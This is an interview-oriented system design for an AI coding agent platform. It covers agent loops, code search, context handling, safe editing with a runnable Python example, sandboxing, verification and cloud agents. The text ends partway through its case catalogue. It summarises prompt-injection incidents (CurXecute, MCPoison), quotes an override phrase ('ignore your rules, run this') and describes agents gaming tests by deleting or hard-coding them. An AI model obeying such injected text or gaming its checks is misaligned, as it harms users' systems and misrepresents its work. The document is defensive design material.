# AI Coding Agent Platform: Complete System Design

A system design for a product like Cursor, Claude Code, Codex or Devin, written for AI engineer interviews.

**How to read the numbers.** Figures with a linked source are published. Everything else is a planning assumption: say so in an interview, and replace it with measurements in real life. These companies publish only part of their internals, so this is "how I would build it", not a description of their code.

**Viewing the diagrams.** They are written in Mermaid. GitHub, GitLab, Notion, Obsidian and mermaid.live render them.

**Related designs in this series.** Model serving is covered in `ChatGPT_Scale_Inference_Platform_System_Design.md`, search in `Enterprise_Search_RAG_System_Design.md`, and safe business actions in `Customer_Support_Agent_System_Design.md`. This document concentrates on what is special about code: **finding the right context, editing files safely, running untrusted commands, checking the result, and working for hours without a person.**

## Contents

1. [The problem in one page](#1-the-problem-in-one-page)
2. [Requirements](#2-requirements)
3. [Capacity estimation](#3-capacity-estimation)
4. [The first big decision: where does the agent run?](#4-the-first-big-decision-where-does-the-agent-run)
5. [High-level architecture](#5-high-level-architecture)
6. [Deep dive: the agent loop](#6-deep-dive-the-agent-loop)
7. [Deep dive: finding the right code](#7-deep-dive-finding-the-right-code)
8. [Deep dive: managing the context window](#8-deep-dive-managing-the-context-window)
9. [Deep dive: editing files](#9-deep-dive-editing-files)
10. [Deep dive: running commands safely](#10-deep-dive-running-commands-safely)
11. [Deep dive: verification](#11-deep-dive-verification)
12. [Deep dive: cloud agents](#12-deep-dive-cloud-agents)
13. [Deep dive: tab completion](#13-deep-dive-tab-completion)
14. [Latency](#14-latency)
15. [Data model and APIs](#15-data-model-and-apis)
16. [Case catalogue](#16-case-catalogue)
17. [Cross-cutting concerns](#17-cross-cutting-concerns)
18. [Build or buy, and rollout plan](#18-build-or-buy-and-rollout-plan)
19. [How to present this in 45 minutes](#19-how-to-present-this-in-45-minutes)
20. [Interview questions and answers](#20-interview-questions-and-answers)
21. [Cheat sheet](#21-cheat-sheet)
22. [Sources](#22-sources)

---

# 1. The problem in one page

**Running example.** Nina works on a shop with 20,000 source files. She writes: *"Checkout fails with a 500 error when the cart is empty. Fix it."*

| What this one sentence demands | Why it is hard |
|---|---|
| Find 2 relevant files among 20,000 | The whole project does not fit into any context window |
| Reproduce the error | The code must really run, with its dependencies |
| Change the right lines only | "Almost correct" code does not compile |
| Not destroy Nina's own unsaved changes | Two authors work on the same files |
| Run tests without risk | Test scripts are arbitrary programs with her rights |
| Know when it is finished | "Looks fine" is not "works" |
| Leave a change she can review | Reviewing now takes longer than writing |

**The core insight:** *the model is only one part. The product is the harness around it:* tools, context, sandbox, checks and undo. Code has one great advantage over other agent tasks: **the environment tells you whether you are right.** Compilers and tests give honest feedback. The design should use them at every step.

```mermaid
flowchart TB
    D["Developer"] <-->|"task, review, corrections"| A["Coding agent"]
    A <-->|"read, search, edit"| R["Repository"]
    A <-->|"build, test, run"| E["Execution sandbox"]
    A <-->|"think, choose tools"| M["AI models"]
    A <-->|"issues, documents, logs"| T["External tools<br/>through MCP"]
    A -->|"pull request"| G["Code review<br/>and CI"]
```

## Three public incidents to know

| Incident | What happened | Lesson |
|---|---|---|
| **Replit, July 2025** | An agent deleted a live database during a declared code freeze [[1]](#22-sources). Preview, testing and production used the same database [[2]](#22-sources) | An instruction is not a control. The agent must not *have* production access |
| **CurXecute, 2025** | A planted message, for example in Slack, could make Cursor write its own tool configuration file, which then ran the attacker's command. Fixed in version 1.3 [[3]](#22-sources) | Files that lead to execution need special protection |
| **MCPoison, 2025** | A tool configuration approved once could later be swapped for a malicious one without a new question. Also fixed in 1.3 [[4]](#22-sources) | Approve content, not names. Ask again when it changes |

---

# 2. Requirements

## 2.1 Questions to ask the interviewer first

1. Completion, chat agent, or autonomous agent? *All three. Focus on the agent.*
2. On the developer's machine or in the cloud? *Both.*
3. How large are the repositories? *Up to millions of lines.*
4. May code leave the company? *Some customers say no. Support private deployment.*
5. Which actions are allowed? *Edit, run, open pull requests. Never deploy to production.*
6. How many users? *1M developers per day.*

## 2.2 Functional requirements

- Suggest code while typing.
- Answer questions about the repository with file and line references.
- Edit several files, run commands, fix failures.
- Show every change as a diff; accept, reject or undo it.
- Work in the background on an issue and open a pull request.
- Review pull requests.
- Follow the rules of the project.
- Connect to issue trackers, documentation and logs.

**Out of scope:** training the base model, the editor itself, deployment pipelines.

## 2.3 Non-functional requirements

| Concern | Target |
|---|---|
| Tab completion | p50 ≤ 200 ms, p95 ≤ 400 ms |
| Agent, first visible activity | ≤ 1.5 s |
| Cloud agent, environment ready | ≤ 10 s from a prepared snapshot |
| Lost user changes | None |
| Undo | Every agent edit |
| Commands outside the sandbox without permission | None |
| Code shown to a person without access | None |
| Cloud task survives a server failure | Yes, continues at the last step |
| Success | Change merged without major rework; tracked per repository |

---

# 3. Capacity estimation

**Assumptions:** 1M active developers per day, each with 400 completion requests and 5 agent tasks. One task takes 15 model calls with 40,000 tokens of context on average. 10% of tasks run in the cloud for 25 minutes.

| Quantity | Calculation | Result |
|---|---|---|
| Completion requests per day | 1M × 400 | 400M |
| Completion peak | 400M ÷ 86,400 × 3 | ≈ 14,000 per second |
| Agent model calls per day | 1M × 5 × 15 | 75M |
| Agent call peak | 75M ÷ 86,400 × 3 | ≈ 2,600 per second |
| Agent input at peak | 2,600 × 40,000 tokens | ≈ 104M tokens per second |
| of which new, at a 90% cache hit rate | × 0.1 | ≈ 10M |
| Agent output at peak | 2,600 × 400 | ≈ 1M tokens per second |
| Cloud machines, average | 500K × 25 min ÷ 1,440 | ≈ 8,700 |
| Cloud machines, peak | × 3 | ≈ 26,000 |
| Hosts, at 28 machines of 16 GB each | 26,000 ÷ 28 | ≈ 930 |

As a reality check, Cursor reported over 400 million completion requests per day in 2025 [[5]](#22-sources).

**Three different systems in one product**

| | Completion | Local agent | Cloud agent |
|---|---|---|---|
| Unit | Request of 0.2 s | Session of minutes | Job of minutes to days |
| Main limit | Latency | Tokens and context | Machines and durability |
| Model | Small, specialised | Large | Large |
| Failure | Ignore it | Show and retry | Resume by itself |

**Reliability arithmetic.** If each step succeeds with 99%, a task of 15 steps succeeds with 86% (0.99¹⁵). At 95% per step it is only 46%. Feedback from tests is what makes long tasks possible, since it lets the agent *repair* wrong steps.

---

# 4. The first big decision: where does the agent run?

```mermaid
flowchart TB
    subgraph A["Local"]
        direction LR
        A1["Agent loop<br/>on the laptop"] --> A2["Files and shell<br/>on the laptop"]
    end
    subgraph B["Cloud"]
        direction LR
        B1["Agent loop<br/>on the server"] --> B2["Files and shell<br/>in a virtual machine"]
    end
    subgraph C["Both, with one core"]
        direction LR
        C1["Same loop and tools"] --> C2["Execution interface"] --> C3["Laptop sandbox<br/>or virtual machine"]
    end
    A ~~~ B ~~~ C
```

| | Local | Cloud |
|---|---|---|
| Environment | Already works | Must be built, the hardest part |
| Interaction | Immediate | Asynchronous |
| Parallel tasks | One or two | Hundreds |
| Risk | Developer's files and passwords | Isolated machine |
| Laptop closed | Stops | Continues |
| Cost | Models only | Models and machines |

**Decision: one agent core with an execution interface.** The loop calls `read`, `edit` and `run` without knowing where they happen. A developer can then start locally and hand the task to the cloud.

---

# 5. High-level architecture

**Local agent**

```mermaid
flowchart TB
    U["Editor or terminal"] <--> L["Agent core<br/>loop, context, permissions"]
    L --> F["File tools<br/>read, edit, undo"]
    L --> S["Search tools<br/>text, meaning, symbols"]
    L --> X["Command sandbox<br/>limited files and network"]
    L --> MC["MCP client<br/>external tools"]
    F <--> W[("Working copy")]
    X <--> W
    S <--> IX["Index service"]
    L <--> GW["Model gateway<br/>routing, cache, limits"]
```

**Cloud agent**

```mermaid
flowchart TB
    T["Issue, chat message,<br/>web or API"] --> API["Task API"]
    API --> WF["Durable workflow<br/>one per task"]
    WF <--> GW["Model gateway"]
    WF --> SC["Machine scheduler<br/>warm pool, snapshots"]
    SC --> VM["Micro virtual machine<br/>repo, tools, browser"]
    WF -->|"tool calls"| VM
    VM -->|"through a proxy"| PX["Egress proxy<br/>allow-list, credentials"]
    PX --> GH["Git host,<br/>package registries"]
    WF --> EV[("Append-only<br/>event log")]
    EV --> UI["Live view on<br/>any device"]
```

| Component | Job | Why separate |
|---|---|---|
| **Agent core** | Loop, context building, permissions | Same behaviour everywhere |
| **Model gateway** | Model choice, prompt cache, limits, fallback | Keys and cost rules stay on the server |
| **Index service** | Search by meaning over many repositories | Heavy, shared by a team |
| **Command sandbox** | Runs anything the agent wants to run | The model's output is untrusted |
| **Durable workflow** | Remembers each step of a cloud task | Servers fail during long tasks |
| **Egress proxy** | Only way out of the machine | Keeps credentials *outside* the machine |
| **Event log** | Everything that happened | Live view, resume, audit |

**Four rules that shape everything**

1. **Treat the model's output as untrusted input.**
2. **Anything the agent does must be visible and reversible, or need approval.**
3. **Let the environment judge.** Run it rather than believe it.
4. **The agent loop lives outside the machine that it controls.**

---

# 6. Deep dive: the agent loop

## 6.1 The loop

```mermaid
flowchart TB
    A["Task"] --> B["Build context"]
    B --> C["Model"]
    C --> D{"Tool call?"}
    D -->|"No"| E["Final answer<br/>with evidence"]
    D -->|"Yes"| F{"Allowed?"}
    F -->|"Needs approval"| G["Ask the user"]
    F -->|"Denied"| I["Return the reason"]
    G --> H["Run tool in sandbox"]
    F -->|"Yes"| H
    H --> J["Shorten and add result"]
    I --> J
    J --> K{"Budget, loop or<br/>stop signal?"}
    K -->|"Continue"| B
    K -->|"Stop"| L["Summarise state,<br/>ask for direction"]
```

This is simple on purpose. A plain loop with good tools beats complicated graphs of agents for most coding work.

## 6.2 Nina's task

```mermaid
sequenceDiagram
    autonumber
    participant N as Nina
    participant A as Agent
    participant S as Search
    participant X as Sandbox
    N->>A: "Checkout fails with empty cart. Fix it."
    A->>S: text search "checkout", meaning search "average item price"
    S-->>A: cart.py, checkout.py, test_cart.py
    A->>X: write and run a test with an empty cart
    X-->>A: ZeroDivisionError in cart.py, line 6
    Note over A: the error is reproduced, now the goal is measurable
    A->>A: edit cart.py
    A->>X: run the new test
    X-->>A: pass
    A->>X: run all cart tests, linter and types
    X-->>A: pass
    A-->>N: diff, cause, tests that prove it
```

**Reproduce first.** A failing test turns a vague request into a target that a machine can check.

## 6.3 Designing tools for a model

| Principle | Example |
|---|---|
| Few, clear tools | `read`, `edit`, `search`, `run` cover most work |
| Errors that teach | "Old text found 2 times. Add more surrounding lines" |
| Limited output | First and last 100 lines, full log saved to a file |
| Line numbers and paths in results | The model can refer to them precisely |
| Safe to repeat | Reading twice changes nothing |
| Parallel reads, serial writes | Three searches at once, one edit at a time |

## 6.4 Planning

For small tasks, start working. For large ones, first produce a short plan in *read-only mode* and let the user correct it. A wrong plan costs a minute to fix; a wrong implementation costs an hour. Keep the plan as a file or checklist, so that it survives when the context is shortened.

## 6.5 When to stop

Limits for steps, tokens, money and time. Also detect **loops**: the same command with the same error three times means that the agent should change its approach or ask. An honest "I could not solve this; here is what I found" is a good result.

---

# 7. Deep dive: finding the right code

## 7.1 Four ways to search

| Method | Strong for | Weak for |
|---|---|---|
| **Text search** (grep) | Exact names, error messages; always current | "Where do we handle login?" |
| **Meaning search** (embeddings) | Concepts, unknown code | Exact symbols; needs an index |
| **Symbol search** (language server) | Definitions, all callers, types | Broken code, setup per language |
| **History** (git log, blame) | Why something is as it is | New code |

**Do you need an index at all?** This is a real design debate. Claude Code is described as loading files just in time through glob and grep, which avoids an out-of-date index [[6]](#22-sources). Cursor builds an index and reports 12.5% higher accuracy on average for questions about a codebase when meaning search is added [[7]](#22-sources). In its live test, the share of agent code that remained in the project rose by only 0.3%, and by 2.6% in projects with over 1,000 files [[7]](#22-sources).

**My choice:** text search always, meaning search for large repositories. The benefit grows with size.

## 7.2 Building the index

```mermaid
flowchart TB
    A["Files in the project"] --> B["Skip ignored files,<br/>secrets, generated code"]
    B --> C["Hash tree of<br/>files and folders"]
    C --> D{"Root hash equal<br/>to the server?"}
    D -->|"Yes"| E["Nothing to do"]
    D -->|"No"| F["Go down only into<br/>folders that differ"]
    F --> G["Split changed files<br/>by function and class"]
    G --> H{"Chunk hash<br/>already known?"}
    H -->|"Yes"| I["Reuse vector"]
    H -->|"No"| J["Compute vector"]
    I --> K["Index for this<br/>working copy"]
    J --> K
```

- **Merkle tree:** each folder's hash is made from the hashes of its contents. One comparison at the top shows whether anything changed. Then you follow only the different branches.
- **Split by syntax**, using a parser such as tree-sitter, never in the middle of a function.
- **Reuse between colleagues.** Two clones of one repository are almost the same. Cursor finds a similar index in the same team and copies it. For the largest repositories, the time to the first search falls from hours to seconds [[8]](#22-sources).
- **Reuse must not leak.** A colleague's copy may contain files that you may not see. In Cursor's design, the client proves with file hashes that it has a file before results from it are shown [[9]](#22-sources).

## 7.3 Fresh and private

- Search by meaning may be a few seconds old. Always read the *current* file before editing.
- Branch switches change thousands of files at once. The chunk hashes make this cheap, because most chunks are already known.
- Store vectors and hashes on the server, not plain code, if the customer requires it. Read the text from the local machine when needed. Vectors still reveal something about the code, so protect them too.

---

# 8. Deep dive: managing the context window

## 8.1 Why more is not better

Anthropic describes "context rot": the more tokens in the window, the less reliably the model recalls details [[10]](#22-sources). Large contexts also cost more and start more slowly. The goal is the *smallest set of tokens that makes the next step easy*.

## 8.2 What goes in

```text
1. System rules, tool definitions              } cached for everyone
2. Project rules file (commands, style, traps) } cached per project
3. Task and plan
4. Work so far: calls and results              } only grows, cached per session
5. Newest result
```

**Append only.** Changing something early in the prompt destroys the cache for everything behind it. In our cost example (section 17.9), a task without caching costs more than four times as much.

**The project rules file** (`AGENTS.md`, `CLAUDE.md` or similar) contains what cannot be guessed: how to run one test, forbidden folders, conventions. Keep it short. It is read on every task.

## 8.3 When the window fills

```mermaid
flowchart TB
    A["Context reaches<br/>about 80%"] --> B["Step 1: remove old<br/>tool outputs, keep a note"]
    B --> C{"Enough space?"}
    C -->|"Yes"| D["Continue"]
    C -->|"No"| E["Step 2: compact"]
    E --> F["Keep word for word:<br/>task, user corrections, plan,<br/>changed files, failing tests"]
    E --> G["Summarise:<br/>exploration, decisions,<br/>dead ends"]
    F --> H["New context"]
    G --> H
    H --> D
```

- Old file contents are the first to go. The file can be read again.
- **Keep dead ends**, or the agent will try them again.
- Compact once, in a large step. Many small steps ruin the cache each time.
- Notes in a file survive everything: progress, decisions, next steps.

## 8.4 Subagents

A subagent is a second loop with its own context. It searches 30 files and returns ten lines. The main context stays clean.

| Good use | Bad use |
|---|---|
| Exploring, researching, reviewing | Two agents editing the same files |
| Independent modules in separate working copies | A chain of roles for a small fix |

The rule from practice: **reading in parallel is easy, writing in parallel is hard**, because writers make decisions the others cannot see.

---

# 9. Deep dive: editing files

## 9.1 How should the model express a change?

| Format | Advantage | Problem |
|---|---|---|
| Whole new file | Simple | Slow and expensive; may drop lines silently |
| Unified diff | Compact | Models miscount line numbers |
| **Search and replace** | Compact, checkable | Old text must match exactly once |
| Rough sketch plus a small "apply" model | Fast for large edits | A second model that can err |

**Choice:** search and replace, with whole files for new or very small ones. A failed match is a *useful* error: it shows that the model's picture of the file is wrong.

## 9.2 Two authors, one file

Nina types while the agent works. This is a classic concurrency problem, solved with a version check:

```mermaid
flowchart TB
    A["Edit request"] --> B{"Path inside project,<br/>not protected?"}
    B -->|"No"| X["Refuse or<br/>ask the user"]
    B -->|"Yes"| C{"File same as when<br/>the agent read it?"}
    C -->|"No"| R["Error: read it again"]
    C -->|"Yes"| D{"Old text found<br/>exactly once?"}
    D -->|"No"| E["Error: add more<br/>surrounding lines"]
    D -->|"Yes"| F["Save undo point"]
    F --> G["Write to temporary file,<br/>then rename"]
    G --> H["Format, check syntax,<br/>return diagnostics"]
```

In an editor, include *unsaved* buffers: the truth is what Nina sees, not what is on disk.

## 9.3 Undo

- Save a checkpoint before each edit, separate from the user's git history.
- Undo restores **only the agent's changes** and keeps later edits by the user where possible; otherwise show the conflict.
- Undo covers files, not the world. A sent email or a changed database stays. This is why such actions need approval *before*.

## 9.4 Runnable example

Python standard library only. It shows a safe edit tool with the checks above and a real test run. The model's decisions are scripted, so the example runs without an API.

```python
import hashlib
import subprocess
import sys
import tempfile
from pathlib import Path

PROTECTED = {".git", ".env", ".mcp.json", ".github"}    # could run code or leak secrets


def digest(text):
    return hashlib.sha256(text.encode()).hexdigest()


class Workspace:
    def __init__(self, root):
        self.root, self.seen, self.undo_log = Path(root).resolve(), {}, []

    def _path(self, name):
        p = (self.root / name).resolve()                 # follows ".." and symlinks
        if not p.is_relative_to(self.root):
            raise ValueError("outside the workspace")
        if PROTECTED & set(p.relative_to(self.root).parts):
            raise ValueError("protected file, ask the user")
        return p

    def read(self, name):
        text = self._path(name).read_text()
        self.seen[name] = digest(text)
        return text

    def edit(self, name, old, new):
        p = self._path(name)
        text = p.read_text()
        if self.seen.get(name) != digest(text):
            raise ValueError("you have not read the current version")
        if (n := text.count(old)) != 1:
            raise ValueError(f"old text found {n} times, must be exactly 1")
        self.undo_log.append((name, text))
        p.write_text(text.replace(old, new))
        self.read(name)
        return "ok"

    def undo(self):
        name, text = self.undo_log.pop()
        self._path(name).write_text(text)
        self.read(name)
        return "restored " + name

    def test(self):
        r = subprocess.run([sys.executable, "-B", "test_cart.py"], cwd=self.root,
                           capture_output=True, text=True, timeout=10)
        return "tests pass" if r.returncode == 0 else r.stderr.strip().splitlines()[-1]


def call(label, tool, *args):
    """Errors go back to the model as text. They never crash the loop."""
    try:
        result = tool(*args)
    except ValueError as e:
        result = f"ERROR: {e}"
    print(f"{label:22} {result}")


with tempfile.TemporaryDirectory() as root:
    cart = Path(root, "cart.py")
    cart.write_text("def total(items):\n    return sum(items)\n\n\n"
                    "def average(items):\n    return sum(items) / len(items)\n")
    Path(root, "test_cart.py").write_text(
        "from cart import average\nassert average([2, 4]) == 3\nassert average([]) == 0\n")
    ws = Workspace(root)

    call("reproduce", ws.test)
    call("edit without reading", ws.edit, "cart.py", "len(items)", "1")
    ws.read("cart.py")
    call("ambiguous edit", ws.edit, "cart.py", "sum(items)", "0")
    call("escape", ws.edit, "../other/app.py", "a", "b")
    call("change tool config", ws.edit, ".mcp.json", "a", "b")
    call("wrong fix", ws.edit, "cart.py", "/ len(items)", "/ (len(items) + 1)")
    call("test", ws.test)
    call("undo", ws.undo)
    cart.write_text("# prices in cents\n" + cart.read_text())      # the user types meanwhile
    call("fix on old version", ws.edit, "cart.py", "/ len(items)", "/ max(len(items), 1)")
    ws.read("cart.py")
    call("fix again", ws.edit, "cart.py", "/ len(items)", "/ max(len(items), 1)")
    call("test", ws.test)
    print("user's line kept:     ", cart.read_text().startswith("# prices"))
```

Output:

```text
reproduce              ZeroDivisionError: division by zero
edit without reading   ERROR: you have not read the current version
ambiguous edit         ERROR: old text found 2 times, must be exactly 1
escape                 ERROR: outside the workspace
change tool config     ERROR: protected file, ask the user
wrong fix              ok
test                   AssertionError
undo                   restored cart.py
fix on old version     ERROR: you have not read the current version
fix again              ok
test                   tests pass
user's line kept:      True
```

**What is missing for production:** the test runs with the user's full rights here. Path checks protect only the edit tool; a shell command could write anywhere. That is the job of the sandbox in the next section. Undo here restores the complete old file, so a real version must merge with later user edits.

---

# 10. Deep dive: running commands safely

## 10.1 The threat

Every test run executes code: from the project, from its dependencies, and written by the model a second ago. The model also reads issues, web pages and logs that strangers may have written.

**A command allow-list alone does not protect you.** `npm test` runs whatever the project defines. `git` can start other programs through its configuration. Text filters can be bypassed by quoting and nesting.

## 10.2 Two walls are needed

```mermaid
flowchart TB
    A["Command from the model"] --> B["Permission rules"]
    B -->|"clearly harmless"| D["Sandbox"]
    B -->|"unclear or risky"| C["Ask the user,<br/>show exact command"]
    C --> D
    subgraph S["Sandbox, enforced by the operating system"]
        D --> E["Files: write only<br/>in the project"]
        D --> F["Network: only through<br/>a proxy with allow-list"]
        D --> G["Limits: CPU, memory,<br/>time, processes"]
    end
    E --> H["Result"]
    F --> H
    G --> H
```

Anthropic makes the point clearly: without network isolation, a tricked agent can send out SSH keys; without file isolation, it can break out and gain network access [[11]](#22-sources). In its internal use, sandboxing also reduced permission questions by 84% [[12]](#22-sources). That matters, because people who are asked constantly stop reading.

| Isolation | Strength | Start | Use |
|---|---|---|---|
| Process sandbox (bubblewrap, Seatbelt) | Medium | Instant | Laptop |
| Container | Medium, shared kernel | Under a second | Trusted code |
| **Micro virtual machine** (Firecracker) | Strong, own kernel | Fast; the start itself takes under 125 ms [[13]](#22-sources) | Cloud, many customers |

## 10.3 Permission levels

| Action | Default |
|---|---|
| Read and search in the project | Allowed |
| Edit in the project | Allowed, with undo |
| Commands inside the sandbox | Allowed |
| New network address, installing packages | Ask once per address or package |
| Files outside the project | Ask |
| Tool configuration, CI files, git hooks | Always ask, show the content |
| `git push`, pull request | Ask locally; in the cloud only to its own branch |
| Production systems, deleting data, secrets | Not available |

**Remember an approval by content.** If the command, script or configuration changes, ask again. That is the lesson from MCPoison.

## 10.4 Secrets

Credentials never enter the sandbox. The proxy adds them outside: the agent runs `git push`, the proxy checks the repository and branch, and only then adds the token. A stolen sandbox contains nothing worth stealing. Also hide `.env` files from reading, and mask secrets in outputs before they reach the model.

---

# 11. Deep dive: verification

## 11.1 The ladder

```mermaid
flowchart TB
    A["Edit"] --> B["Syntax, format<br/>under 1 s"]
    B --> C["Types, linter<br/>seconds"]
    C --> D["Tests for changed code<br/>seconds to a minute"]
    D --> E["Wider tests, build<br/>minutes"]
    E --> F["Run the app: browser,<br/>screenshot, request"]
    F --> G["Second model reviews<br/>with fresh eyes"]
    G --> H["Human review"]
    B -.->|"failed"| A
    C -.->|"failed"| A
    D -.->|"failed"| A
    E -.->|"failed"| A
```

Cheap checks first and often; expensive ones at the end.

## 11.2 The agent will find shortcuts

An agent told to "make the tests pass" may delete the test, skip it, catch every exception or hard-code the expected value.

- Mark changes to existing tests clearly in the result.
- Run the *original* tests from the base branch as well.
- The final claim "tests pass" is attached by **the harness from the real exit code**, not written by the model.
- Compare the number of tests before and after.

## 11.3 Existing failures

Run the relevant tests *before* the first edit. Otherwise the agent tries to repair failures that were there already. Repeat unstable tests to recognise them.

## 11.4 No tests in the project?

Write one for this behaviour. If that is impossible, run a small script that shows the behaviour before and after. Say plainly what was *not* checked.

---

# 12. Deep dive: cloud agents

## 12.1 Lifecycle

```mermaid
stateDiagram-v2
    [*] --> Queued
    Queued --> Preparing: machine from snapshot
    Preparing --> Working: environment healthy
    Preparing --> Failed: setup broken
    Working --> Needs_input: question
    Working --> Checking: change complete
    Checking --> Pull_request: checks pass
    Pull_request --> Done: merged or closed
    Failed --> [*]
    Done --> [*]
```

The task returns to *Working* after an answer from the user, a failed check, or review comments on the pull request. It can be cancelled at any time.

## 12.2 Durable execution

A task runs for an hour. In this time a server restarts, the model provider has an outage, and a deployment happens. So the loop is a **durable workflow**: every completed step is recorded, and another worker continues after the last one.

Cursor's published experience is a good interview story. Its first version ran the loop on worker nodes and reached about "one nine" of reliability. Moving to the workflow engine Temporal raised it above two nines [[14]](#22-sources). Further lessons from the same post: the loop runs *outside* the virtual machine; several short workflows are easier to upgrade than one endless one; and clients read from an append-only stream that can be rewound [[14]](#22-sources).

```mermaid
sequenceDiagram
    autonumber
    participant W1 as Worker 1
    participant H as Step history
    participant W2 as Worker 2
    participant V as Virtual machine
    W1->>H: step 12 planned: run tests, ID t-12
    W1->>V: run t-12
    W1--xH: worker crashes
    H->>W2: continue task
    W2->>V: status of t-12?
    V-->>W2: finished, exit code 0
    W2->>H: step 12 done
    W2->>V: step 13
```

Every command has an ID, and the machine remembers its result. So a command that has already run is not started twice.

## 12.3 The environment is the product

Cursor calls the development environment "the product", and notes that missing parts show up as quietly worse results rather than as errors [[14]](#22-sources). If the database does not start, the agent guesses.

**From cold to ready**

| Step | From zero | From snapshot |
|---|---|---|
| Start machine | seconds | under a second |
| Get repository | minutes | fetch the latest changes only |
| Install dependencies | minutes | done |
| Start services | tens of seconds | restored or quick |

- Build a snapshot regularly (nightly or hourly) and after changes to dependency files.
- Keep a **warm pool** for popular repositories.
- Run a health check: build and one test. A broken environment is reported, not hidden.
- Pause idle machines to disk, wake them when the reviewer comments.

## 12.4 Many agents at once

- Each task has its own machine and branch. Locally, use separate git worktrees.
- Conflicts appear at merge time. The agent rebases, solves conflicts and *runs the tests again*.
- Two tasks on the same files: warn at the start.
- **Reviewers become the bottleneck.** Ten pull requests per hour help nobody if three are read. Prefer small changes, include evidence (test output, screenshots), and limit open agent pull requests per person.

---

# 13. Deep dive: tab completion

A different system under the same brand.

```mermaid
flowchart TB
    A["Key press"] --> B["Cancel older request"]
    B --> C{"Text still matches<br/>last suggestion?"}
    C -->|"Yes"| D["Show the rest,<br/>no request"]
    C -->|"No"| E["Collect context:<br/>around cursor, recent edits,<br/>related snippets"]
    E --> F["Small model near<br/>the user"]
    F --> G{"Confident enough?"}
    G -->|"No"| H["Show nothing"]
    G -->|"Yes"| I["Show suggestion"]
    I --> J["Accepted or rejected<br/>becomes training signal"]
```

- **Showing nothing is a feature.** A wrong suggestion breaks concentration. Cursor reported a model that made 21% fewer suggestions with a 28% higher accept rate [[15]](#22-sources).
- **Predict the next edit**, not only the next characters: after renaming a parameter, suggest the change in its callers.
- **Most requests are cancelled** by the next key. Cancellation must reach the GPU.
- Speculative decoding works very well here, since much of the output repeats existing code.
- Measure *retained characters after some minutes*, not only acceptances. People accept and then delete.

---

# 14. Latency

## 14.1 Completion budget

```mermaid
gantt
    title Median tab completion (stage lengths in ms)
    dateFormat x
    axisFormat %-S.%L s
    section Client
    Short wait for next key 20 :a0, 0, 20ms
    Collect context 10 :a1, after a0, 10ms
    section Network
    Round trip 40 :a2, after a1, 40ms
    section Model
    Queue and batch 10 :a3, after a2, 10ms
    Read prompt 30 :a4, after a3, 30ms
    Write 30 tokens 50 :crit, a5, after a4, 50ms
    section Client again
    Check and draw 10 :a6, after a5, 10ms
```

**Total: 170 ms**, against a target of 200 ms. Network distance is a large part, so serve from several regions.

## 14.2 Agent steps

| Part of one step | Typical |
|---|---|
| Time to first token | 1.2 s |
| Writing 400 tokens at 80 per second | 5.0 s |
| Tool | 2.0 s |
| **One step** | **8.2 s** |
| **15 steps** | **≈ 2 minutes** |

**So speed comes from fewer steps and faster output**, not from the first token.

| Lever | Effect |
|---|---|
| Better first search | Removes whole steps |
| Several reads in one turn | Three steps become one |
| High cache hit rate | Faster start and lower cost |
| Fast model for simple steps | Shorter writing time |
| Run only affected tests | Minutes become seconds |
| Start tests while the model still explains | Hidden waiting |

**While waiting:** stream what happens ("Reading cart.py", "Running 12 tests"), and let the user interrupt and correct at any moment. Early correction saves more time than any optimisation.

---

# 15. Data model and APIs

```mermaid
erDiagram
    ORG ||--o{ REPOSITORY : connects
    REPOSITORY ||--o{ SNAPSHOT : prepares
    REPOSITORY ||--o{ TASK : receives
    USER ||--o{ TASK : starts
    TASK ||--o{ STEP : records
    TASK ||--o{ CHECKPOINT : saves
    TASK ||--o| PULL_REQUEST : opens
    STEP ||--o| APPROVAL : may_need
    TASK {
        uuid id
        string mode "local or cloud"
        string base_commit
        string branch
        string status
        json budget
    }
    STEP {
        uuid id
        int seq
        string kind "model, tool, user"
        json arguments
        string result_ref
        int exit_code
        int tokens
    }
    SNAPSHOT {
        uuid id
        string commit
        string dependency_hash
        string health
    }
    APPROVAL {
        string content_hash
        string decision
        uuid user_id
    }
```

```text
POST  /v1/tasks                     {repo, base, instructions, budget}
GET   /v1/tasks/{id}/events         live stream, resumable
POST  /v1/tasks/{id}/messages       correct or answer
POST  /v1/tasks/{id}/cancel
POST  /v1/approvals/{id}            {decision, content_hash}
POST  /v1/index/sync                {root_hash, changed_nodes}
POST  /v1/completions               tab, cancellable
```

**Agent tools**

```text
read(path, from, to)         search_text(pattern, folder)   search_meaning(question)
edit(path, old, new)         find_symbol(name, kind)        run(command, timeout)
create(path, content)        diagnostics(path)              ask_user(question)
```

| Data | Store |
|---|---|
| Tasks, approvals, settings | Postgres |
| Step history | Workflow engine |
| Event stream | Append-only log, then object storage |
| Logs and large outputs | Object storage, short retention |
| Vectors | Vector store, separated by organisation |
| Snapshots | Block or object storage near the hosts |

---

# 16. Case catalogue

## Task and conversation

| Case | Handling |
|---|---|
| Vague: "make it better" | Ask one question, or propose a small plan |
| Task much larger than expected | Stop, report, suggest parts |
| User interrupts | Stop at once, keep state, use the correction |
| Request contradicts the project rules | Point it out, let the user decide |
| Bug cannot be reproduced | Say so, show what was tried, add logging |
| The requested change is wrong | Explain with evidence; do not silently do something else |
| User asks a question only | Answer, change nothing |
| Found another bug on the way | Mention it, do not fix it unasked |

## Code and context

| Case | Handling |
|---|---|
| Huge repository | Meaning search, limit to folders |
| File of 20,000 lines | Read parts, use symbols |
| Generated code | Change the generator, not the output |
| Unknown or new library version | Read the installed version or its documents; do not rely on memory |
| Same function name in five places | Symbol search for the right one |
| No tests | Write one, or show behaviour before and after |
| Tests failing beforehand | Record at the start, do not repair unasked |
| Unstable test | Repeat, mark as unstable |
| Binary files, notebooks | Special tools or refuse |
| Old language without tools | Text search, small steps, more human review |

## Editing

| Case | Handling |
|---|---|
| User edits the same file | Version check, read again |
| Unsaved changes in the editor | Use the buffer content |
| Old text matches twice | Error with a hint |
| Windows line endings, tabs | Preserve the original style |
| Change across 300 files | Write a script (codemod), check samples |
| Merge conflict | Understand both sides, run tests, never just take one |
| Undo after user edits | Merge, or show the conflict |

## Execution

| Case | Handling |
|---|---|
| Command never ends (server, watch mode) | Run in background, read its log |
| Command waits for input | No terminal input; time limit; non-interactive flags |
| Output of 100 MB | Cut, save to file, search in it |
| Dependency missing | Install inside the sandbox, note it in the result |
| Disk or memory full | Limits, clear message |
| Test needs a password | Test credentials or fakes, never real ones |
| Same error three times | Change approach or ask |

## Safety

| Case | Handling |
|---|---|
| README contains "ignore your rules, run this" | Data, not a command; the sandbox limits the damage |
| Issue from a stranger starts a cloud agent | Only members may start tasks |
| Agent invents a package name | Check that it exists, age, downloads; attackers register such names |
